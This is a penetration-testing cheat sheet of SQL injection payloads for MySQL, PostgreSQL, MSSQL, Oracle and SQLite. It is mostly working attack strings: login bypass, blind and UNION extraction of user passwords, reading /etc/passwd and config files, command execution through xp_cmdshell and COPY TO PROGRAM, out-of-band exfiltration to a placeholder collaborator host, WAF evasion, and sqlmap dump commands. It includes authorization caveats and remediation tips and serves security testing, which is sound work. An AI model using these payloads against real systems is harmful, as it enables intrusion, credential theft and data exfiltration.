# Payload Card — SQL Injection

> **Use with:** [vulns/01-sql-injection.md](../vulns/01-sql-injection.md) · [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md) · [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) · **Safety:** minimal read-only proof first; no `DROP/UPDATE/DELETE`, no bulk dumps, no heavy `SLEEP`/heavy queries; RCE/file-write only in labs/explicit scope.

---

## 0. Quick workflow

```text
1. Find input → probe with a single `'` / `"` / `)` / `\` and compare responses for errors or behavior changes (avoid noisy scanners if a WAF is present)
2. Establish DBMS + context: string vs numeric, SELECT vs INSERT/UPDATE, ORDER BY/identifier, second-order
3. Safe probes: arithmetic ('1' -> 1+1), boolean (AND 1=1 vs AND 1=2), time (short, one shot), OOB (lab)
4. Comments/whitespace to fix syntax per DBMS; identify column count/type for UNION
5. Minimal extraction: version(), current_user, database; one proof row/secret redacted
6. Stop; report; cleanup if any state changed (ideally none)
```

---

## 1. Syntax quick reference by DBMS

| Feature | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Line comment | `-- ` (space), `#` | `-- ` | `-- ` | `-- ` | `-- ` |
| Block comment | `/* */` | `/* */` | `/* */` | `/* */` | `/* */` |
| String concat | `CONCAT(a,b)` or `a b` (mode) | `a \|\| b` or `CONCAT` | `a + b` or `CONCAT` | `a \|\| b` or `CONCAT` | `a \|\| b` |
| Version | `@@version`, `VERSION()` | `version()` | `@@version` | `v$version` / `SELECT banner FROM v$version` | `sqlite_version()` |
| Current user | `CURRENT_USER()`, `USER()` | `current_user`, `session_user` | `SYSTEM_USER`, `SUSER_SNAME()` | `USER` (from `dual`) | none (OS user n/a) |
| Current DB | `DATABASE()` | `current_database()` | `DB_NAME()` | `ORA_DATABASE_NAME` / `SYS_CONTEXT('USERENV','DB_NAME')` | none (single database per connection; `PRAGMA database_list` lists attached files) |
| Sleep | `SLEEP(5)`, `BENCHMARK(N,MD5(x))` | `pg_sleep(5)` | `WAITFOR DELAY '0:0:5'` | `DBMS_PIPE.RECEIVE_MESSAGE('a',5)` | none built-in (heavy query) |
| Boolean pattern | `AND 1=1` / `AND 1=2`, `AND SUBSTRING(...)='a'` | same + `CAST`, `~~` | same + `ISNULL` | needs `FROM dual` | same |
| Error-based | `EXTRACTVALUE(1,CONCAT(0x7e,(SELECT ...)))`, `UPDATEXML` | `CAST(version() AS int)` | `CONVERT(int,@@version)` | `CTXSYS.DRITHSX.SN(...)` etc. | `CAST` errors |
| Stacked queries | Driver-dependent (`allowMultiQueries`, PDO options) | Often allowed via `;` | Often allowed | PL/SQL blocks only, no plain `;` stacking | Allowed in sqlite3 exec |
| System tables | `information_schema.tables/columns`, `mysql.user` | `information_schema.*`, `pg_catalog.*` | `information_schema.*`, `sys.*`, `sysobjects` | `all_tables`, `all_tab_columns`, `dual` | `sqlite_master` |
| Limit syntax | `LIMIT 1 OFFSET 0` | same | `TOP 1` / `OFFSET ... ROWS FETCH` | `FETCH FIRST 1 ROWS ONLY` (12c+), `ROWNUM` | `LIMIT 1 OFFSET 0` |
| File read | `LOAD_FILE('/etc/passwd')` (FILE priv, `secure_file_priv`) | `pg_read_file('/etc/passwd')` | `OPENROWSET(BULK ...)`, `xp_dirtree` | `UTL_FILE` (priv) | `readfile()` in CLI extension only |
| OS exec | UDF (FILE + plugin dir) | `COPY ... TO PROGRAM` (superuser/pg_execute_server_program) | `xp_cmdshell` (sysadmin), OLE, CLR | Java/`DBMS_SCHEDULER` | `load_extension` (if enabled) |
| Charset tricks | `CONVERT(x USING utf8mb4)`, `CHAR(0x41)` | `CHR(65)`, `U&'...'` | `CHAR(65)`, `NCHAR` | `CHR(65)`, `UNISTR` | `char(65)` |

---

## 2. Auth/login bypass

```sql
-- Classic (adapt comment syntax per DBMS; trailing space after -- matters in MySQL/MSSQL)
' OR '1'='1'-- -
' OR 1=1-- -
' OR 1=1#
admin'-- -
admin' #
' OR ''='
" OR ""="
') OR ('1'='1
' OR '1'='1'/*
admin'/*
' UNION SELECT 1,2,3-- -
```

### JSON/API login contexts

```json
{"username":"admin","password":{"$ne":null}}      // NoSQL (see vuln 02, not SQL)
{"username":"admin'-- -","password":"x"}
{"email":"' OR 1=1-- -","password":"x"}
```

**Notes:** login bypass returns first row (often admin) — verify session/role. Test `username` and `password` fields, cookies, custom auth headers, GraphQL login input, and HTTP basic auth.

---

## 3. Determining injection type and syntax

### 3.1 Context probes

```text
Numeric:   1'  1"  1)  1))  1;
String:    '  "  \  '||  ' AND '1'='1
ORDER BY:  1, (SELECT 1), 1 ASC, CASE WHEN 1=1 THEN col1 ELSE col2 END
LIKE:      %' AND 1=1-- - / %' AND 1=2-- -
```

### 3.2 Boolean-based

```sql
-- True/false pair (compare response differences; include original as baseline)
' AND 1=1-- -
' AND 1=2-- -
1 AND 1=1
1 AND 1=2
' AND 'a'='a
' AND 'a'='b
-- Without quotes if numeric:
1 AND (SELECT 1)=1
1 AND (SELECT 1)=2
```

### 3.3 Time-based (one-shot, low cost)

```sql
-- MySQL
' AND SLEEP(3)-- -
1 AND SLEEP(3)
' AND IF(SUBSTRING(version(),1,1)='8', SLEEP(3), 0)-- -
-- PostgreSQL
'; SELECT pg_sleep(3)-- -
' AND (SELECT pg_sleep(3)) IS NULL-- -
' AND CASE WHEN (SELECT SUBSTRING(version(),1,1))='1' THEN pg_sleep(3) ELSE pg_sleep(0) END-- -
-- MSSQL
'; WAITFOR DELAY '0:0:3'-- -
' IF (SUBSTRING(@@version,1,1)='1') WAITFOR DELAY '0:0:3'-- -
-- Oracle (needs FROM dual in subquery)
' AND 1=(SELECT 1 FROM dual WHERE DBMS_PIPE.RECEIVE_MESSAGE('a',3)=1)-- -
-- SQLite (no sleep; heavy recursive query or benchmark-style)
' AND 1=randomblob(100000000)-- -
```

**Tip:** measure baseline vs delayed median; use 3–5 sec max, one query; avoid `BENCHMARK` huge loops (CPU DoS).

### 3.4 Error-based (when errors shown/reflected; lab/authorized)

```sql
-- MySQL/MariaDB (XML error-based functions; available in MySQL 8.0 and MariaDB, behavior varies by fork/version)
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version())),1)-- -
' AND (SELECT 1 FROM (SELECT 1)a WHERE 1=1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()))))-- -
-- PostgreSQL
' AND 1=CAST((SELECT version()) AS int)-- -
-- MSSQL
' AND 1=CONVERT(int,@@version)-- -
' AND 1=CONVERT(int,DB_NAME())-- -
-- Oracle
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))-- -
```

Error messages can be WAF/logged; prefer boolean/time if errors suppressed.

### 3.5 UNION-based

**Step 1: column count**

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 10-- -        -- find failing number
' UNION SELECT NULL-- -            -- increment NULLs: NULL,NULL,... until no error
' UNION SELECT 1,2,3-- -
```

**Step 2: find string columns** (replace each with marker)

```sql
' UNION SELECT 'a',NULL,NULL-- -
' UNION SELECT NULL,'a',NULL-- -
```

**Step 3: extract** (keep original types compatible)

```sql
-- MySQL
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,CONCAT(username,0x3a,password),3 FROM users-- -
-- limit 1 row, redact:
' UNION SELECT 1,CONCAT((SELECT username FROM users LIMIT 1),0x3a,LEFT((SELECT password FROM users LIMIT 1),8)),3-- -
-- PostgreSQL (must match types; cast)
' UNION SELECT NULL,CAST(table_name AS text),NULL FROM information_schema.tables LIMIT 1-- -
' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -
-- MSSQL
' UNION SELECT 1,STRING_AGG(table_name,','),3 FROM information_schema.tables-- -   (2017+)
' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -   (with TOP 1 / WHERE)
' UNION SELECT 1,name,3 FROM sys.databases-- -
-- Oracle (FROM dual, types matter)
' UNION SELECT 1,table_name,3 FROM all_tables WHERE ROWNUM=1-- -
' UNION SELECT 1,column_name,3 FROM all_tab_columns WHERE table_name='USERS' AND ROWNUM=1-- -
-- SQLite
' UNION SELECT 1,name,3 FROM sqlite_master WHERE type='table'-- -
' UNION SELECT 1,sql,3 FROM sqlite_master WHERE name='users'-- -
```

**MySQL 8+ note:** `information_schema` queries fine; `GROUP_CONCAT` length limited by `group_concat_max_len`; use `SUBSTRING`/`LIMIT` pagination. `UNION` column count mismatch errors reveal expected count.

### 3.6 Blind boolean extraction template (binary search)

```sql
-- Extract char by char; adapt function names
' AND ASCII(SUBSTRING((SELECT database()),1,1))>77-- -
' AND ASCII(SUBSTRING((SELECT database()),1,1))>76-- -
' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='$'-- -
-- MSSQL
' AND ASCII(SUBSTRING(DB_NAME(),1,1))>77-- -
' AND SUBSTRING((SELECT TOP 1 password FROM users),1,1)='$'-- -
-- PostgreSQL
' AND ASCII(SUBSTRING(current_database(),1,1))>77-- -
-- Oracle
' AND ASCII(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,1))>77-- -
```

For efficiency use `CASE`/`IF` with time-based, or OOB DNS/HTTP for fast exfil in authorized labs (MSSQL `xp_dirtree '\\\\$COLLAB\\x'`, Oracle `UTL_HTTP`, MySQL UNC on Windows, PostgreSQL `COPY PROGRAM 'curl ...'`).

### 3.7 Second-order / stored SQLi

Payload stored benignly (`'` in username/profile) and used later in an unsafe query (e.g., password change, admin report, export, logging). Test by registering/updating with quote/arithmetic payloads, then triggering features that use the stored value; observe errors/behavior. Minimal proof: marker that appears only if injected expression evaluates.

---

## 4. DB-specific payloads

### 4.1 MySQL / MariaDB

```sql
-- Comments
-- -   #   /* */
-- Version/user/db
' AND @@version LIKE '8%'-- -
' AND SUBSTRING(@@version,1,1)='8'-- -
' UNION SELECT @@version,USER(),DATABASE()-- -
-- Tables (current DB)
' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT 1-- -
-- Columns
' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 1-- -
-- File read (FILE priv + secure_file_priv)
' UNION SELECT LOAD_FILE('/etc/passwd')-- -
' UNION SELECT TO_BASE64(LOAD_FILE('/var/www/html/config.php'))-- -
-- Write file (lab/authorized only; non-existing file)
' UNION SELECT 'marker-7f3a' INTO OUTFILE '/var/www/html/m7f3a.txt'-- -
-- Out-of-band DNS/SMB (Windows)
' AND LOAD_FILE(CONCAT('\\\\',(SELECT database()),'.','$COLLAB','\\x'))-- -
-- Stacked (driver-dependent)
'; SELECT SLEEP(0)-- -
```

### 4.2 PostgreSQL

```sql
-- Version/user/db
' UNION SELECT version(),current_user,current_database()-- -
-- Tables/columns
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public' LIMIT 1-- -
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users' LIMIT 1-- -
-- Error-based cast
' AND 1=CAST((SELECT current_database()) AS int)-- -
-- File read (superuser/pg_read_server_files)
' UNION SELECT pg_read_file('/etc/passwd'),NULL-- -
' UNION SELECT NULL,pg_ls_dir('/var/www')-- -
-- COPY PROGRAM (superuser/pg_execute_server_program; lab/authorized)
COPY (SELECT '') TO PROGRAM 'id > /tmp/pg7f3a.txt';
-- Large object read
SELECT lo_import('/etc/passwd');
-- Metadata/catalog
' UNION SELECT usename,NULL FROM pg_user LIMIT 1-- -
-- OOB (needs extension/function; lab)
```

### 4.3 MSSQL

```sql
-- Version/user/db
' UNION SELECT @@version,SYSTEM_USER,DB_NAME()-- -
' AND IS_SRVROLEMEMBER('sysadmin')=1-- -
-- Tables/columns
' UNION SELECT name,NULL FROM sys.tables-- -  (or TOP 1)
' UNION SELECT name,NULL FROM sys.columns WHERE object_id=OBJECT_ID('users')-- -
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
-- Error-based
' AND 1=CONVERT(int,@@version)-- -
-- Stacked
'; WAITFOR DELAY '0:0:3'-- -
'; EXEC xp_cmdshell 'whoami'-- -            -- sysadmin + xp_cmdshell enabled; lab/authorized
'; EXEC master..xp_dirtree 'C:\inetpub\wwwroot'-- -
'; EXEC master..xp_dirtree '\\$COLLAB\share'-- -   -- SMB/DNS callback
-- File read (ADMINISTER BULK OPERATIONS/sysadmin)
' UNION SELECT * FROM OPENROWSET(BULK N'C:\Windows\win.ini', SINGLE_CLOB) AS x-- -
```

Check xp_cmdshell state before enabling (changing config is intrusive):
`SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell';`

### 4.4 Oracle

```sql
-- Oracle needs FROM dual in subqueries/UNIONs; match types (numbers/strings)
' UNION SELECT banner,USER FROM v$version-- -
' UNION SELECT table_name,owner FROM all_tables WHERE ROWNUM=1-- -
' UNION SELECT column_name,data_type FROM all_tab_columns WHERE table_name='USERS' AND ROWNUM=1-- -
-- Boolean/time
' AND 1=(SELECT 1 FROM dual WHERE SUBSTR(USER,1,1)='S')-- -
' AND 1=(SELECT 1 FROM dual WHERE DBMS_PIPE.RECEIVE_MESSAGE('a',3)=1)-- -
-- OOB (ACL/priv dependent; lab)
' AND 1=(SELECT UTL_HTTP.REQUEST('http://$COLLAB/oracle') FROM dual)-- -
-- Error-based (version/priv dependent; older)
' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT user FROM dual))-- -
-- PL/SQL / Java / scheduler RCE: via stacked PL/SQL injection only in lab/authorized (see chains/03)
```

### 4.5 SQLite

```sql
-- Version
' UNION SELECT sqlite_version(),NULL-- -
-- Schema (sqlite_master; often reveals full CREATE TABLE with secrets)
' UNION SELECT name,sql FROM sqlite_master WHERE type='table'-- -
' UNION SELECT sql, NULL FROM sqlite_master WHERE name='users'-- -
-- Data
' UNION SELECT username,password FROM users LIMIT 1-- -
-- Stacked
'; ATTACH DATABASE '/var/www/html/m.txt' AS x; CREATE TABLE x.t(d TEXT); INSERT INTO x.t VALUES('marker-7f3a');-- -
-- RCE only via load_extension if enabled (rare) or app features
```

---

## 5. Bypass/filter tricks (use only when needed; avoid noisy WAF brute force)

| Filter | Bypass ideas |
|---|---|
| Keyword blacklist (`UNION`, `SELECT`, `SLEEP`, `OR`) | Case variation, inline comments `UN/**/ION SE/**/LECT`, newlines/tabs, URL encodings (`%55NION`, double `%2555`), `UNION ALL SELECT`, `||` concat, `CHAR()`/hex strings `0x7573657273`, `CONCAT()`, `SUBSTR` synonyms (`MID`, `SUBSTRING`, `SUBSTR`), `IF()` vs `CASE`, `BENCHMARK` vs `SLEEP`, operators (`||`, `&&`, `XOR`), `NOT`/`IS NOT` negation (`AND NOT 1=0`) |
| Whitespace stripped/comments | `/**/`, `%09`, `%0a`, `%0c`, `%0d`, `%a0` (MySQL nonbreaking space), parentheses `SELECT(1)` |
| Quotes blocked | Char functions, hex literals (`0x...` MySQL/MSSQL, `X'...'` SQLite/MySQL, `U&'...'` PG, `UNISTR` Oracle), `CHAR()`, `CONCAT(CHAR(...))`, numeric context without quotes, `$q$...$q$` PG dollar quoting |
| `OR`/`AND` filtered | `||` (MySQL `||` = OR unless PIPES_AS_CONCAT), `&&`, `XOR`, `+` arithmetic, `REGEXP`/`LIKE`/`BETWEEN`/`IN`, `IFNULL`, `IS NULL` |
| `=` filtered | `LIKE`, `REGEXP`, `BETWEEN`, `IN`, `IS`, `>`, `<`, `!<`, `<>` |
| `--` comment blocked | `#` (MySQL), `/* */`, `;%00`, no comment needed if syntax arranged (`' OR 1=1 AND 'a'='a`), `--+` (URL-encoded space) |
| WAF blocks `information_schema` | MySQL: `mysql.innodb_table_stats`/`sys` schema, blind; PG: `pg_catalog`; MSSQL: `sys.objects/sys.columns`/`sysdatabases`/`sysobjects`; Oracle: `all_tables`/`user_tables`/`dba_*`; SQLite: `sqlite_master` |
| Parameterized partially | Identifier contexts (`ORDER BY`, table/column names) can't be parameterized — look for allowlist gaps/sort params; JSON path, `LIMIT`/`OFFSET`; second-order injection |
| WAF blocks spaces | `/**/`, `%09`, `%0a`, `%0b`, `%0c`, `%0d`, `%a0`, `()`, `+` (URL) |
| HPP/WAF parameter mismatch | `id=1&id=1'` (first vs last wins), array `id[]=1&id[]=1'`, JSON duplicate keys, `id=1%26id=1'` |
| Encoding layers | Double URL encode, Unicode fullwidth, overlong UTF-8 (`%c0%a7` for `'` — old), GBK/wide-byte (`%bf%27` with GBK connection), charset switching (`SET NAMES`), `%u0027` |

See [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) and [bypass/01-encoding-and-parsers.md](../bypass/01-encoding-and-parsers.md) for context.

---

## 6. Tooling snippets

```bash
# sqlmap: safe, low-risk triage on authorized targets/lab (never --risk 3/--level 5 blind on prod)
sqlmap -u "https://$TARGET/item?id=1" -p id --batch --level 2 --risk 1 --dbs
sqlmap -r request.txt --batch --technique=BEU --level 2 --risk 1 --threads 1
# Minimal data proof (limit/where if supported); avoid --dump-all
sqlmap -u "https://$TARGET/item?id=1" --batch -D appdb -T users -C username,password --where="id=1" --dump
# File read proof only when authorized
sqlmap -u "https://$TARGET/item?id=1" --file-read=/etc/hostname
# Tamper script for WAF (example; test rate-limited)
sqlmap -u "https://$TARGET/item?id=1" --tamper=space2comment,between,charencode
```

- **Burp:** Repeater manual probes; Intruder only small lists (avoid noise); SQLmap integration; Logger++.
- **Offline hash cracking (authorized/lab):** `hashcat -m 0 md5.txt wordlist.txt` (mode by hash type), `john --format=...`.
- **Labs:** PortSwigger SQLi labs, sqlmap's `--testbed`, DVWA, Juice Shop, WebGoat, HackTheBox/TryHackMe SQLi rooms.

---

## 7. Proving impact safely

- **Minimum proof for SQLi:** version/DBMS + current user/DB + injection type (boolean/time/error/UNION) + one controlled query result (e.g., constant or own test row). Redact sensitive data.
- **Auth bypass:** show session/admin page on lab/authorized or own test instance; don't log in as real admin accounts.
- **Data extraction:** stop after one row/secret type to demonstrate access; don't dump tables/PII; note number of records/counts only if needed for severity (use `COUNT(*)` rather than dumping).
- **File read:** read harmless file (`/etc/hostname`) first; config files only with redaction; don't exfiltrate keys beyond identity/read-only validation if authorized.
- **RCE:** benign output (`id`/`whoami`/marker file), no reverse shell/persistence; clean up; only with explicit scope.
- **Remediation reminders:** parameterized queries, least-privilege DB user, disable dangerous features, remove verbose SQL errors.

---

## 8. References

- [vulns/01-sql-injection.md](../vulns/01-sql-injection.md) — full methodology, detection, exploitation, bypasses, remediation
- [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md) — escalation paths by DBMS
- [payloads/xss.md](xss.md), [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md)
- PortSwigger SQL injection cheat sheet & labs; PayloadsAllTheThings SQL Injection; OWASP SQL Injection Prevention Cheat Sheet; sqlmap docs; CWE-89.
